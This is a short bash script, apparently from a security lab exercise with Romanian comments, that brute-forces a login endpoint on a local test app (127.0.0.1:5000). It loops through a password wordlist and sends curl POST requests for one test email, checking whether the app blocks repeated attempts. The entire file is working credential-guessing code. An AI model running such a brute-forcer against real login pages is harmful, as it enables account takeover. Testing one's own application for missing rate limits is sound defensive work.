#!/bin/bash

# Atac 4.3 - Brute Force / No Rate Limiting
# Incercam mai multe parole pentru acelasi email.
# Daca parola este gasita fara blocare sau limitare, aplicatia este vulnerabila.

BASE_URL="http://127.0.0.1:5000"
TARGET_EMAIL="aarika@test.com"
PASSWORD_FILE="attacks/examples/passwords.txt"
MAX_ATTEMPTS=50

echo "[*] Attack 4.3 - Brute Force / No Rate Limiting"

if [ ! -f "$PASSWORD_FILE" ]; then
    echo "[-] Password file not found: $PASSWORD_FILE"
    exit 1
fi

COUNT=0

while IFS= read -r PASSWORD || [ -n "$PASSWORD" ]; do
    # Sarim peste liniile goale din wordlist.
    if [ -z "$PASSWORD" ]; then
        continue
    fi

    COUNT=$((COUNT + 1))

    if [ "$COUNT" -gt "$MAX_ATTEMPTS" ]; then
        echo "[-] Password not found in first $MAX_ATTEMPTS attempts."
        exit 1
    fi

    RESPONSE=$(curl -s -i -X POST "$BASE_URL/api/login" \
        -H "Content-Type: application/json" \
        -d "{\"email\":\"$TARGET_EMAIL\", \"password\":\"$PASSWORD\"}")

    if echo "$RESPONSE" | grep -q "HTTP/1.1 200 OK"; then
        echo "[+] Password found: $PASSWORD"
        echo "$RESPONSE"
        exit 0
    fi

done < "$PASSWORD_FILE"

echo "[-] Password not found."
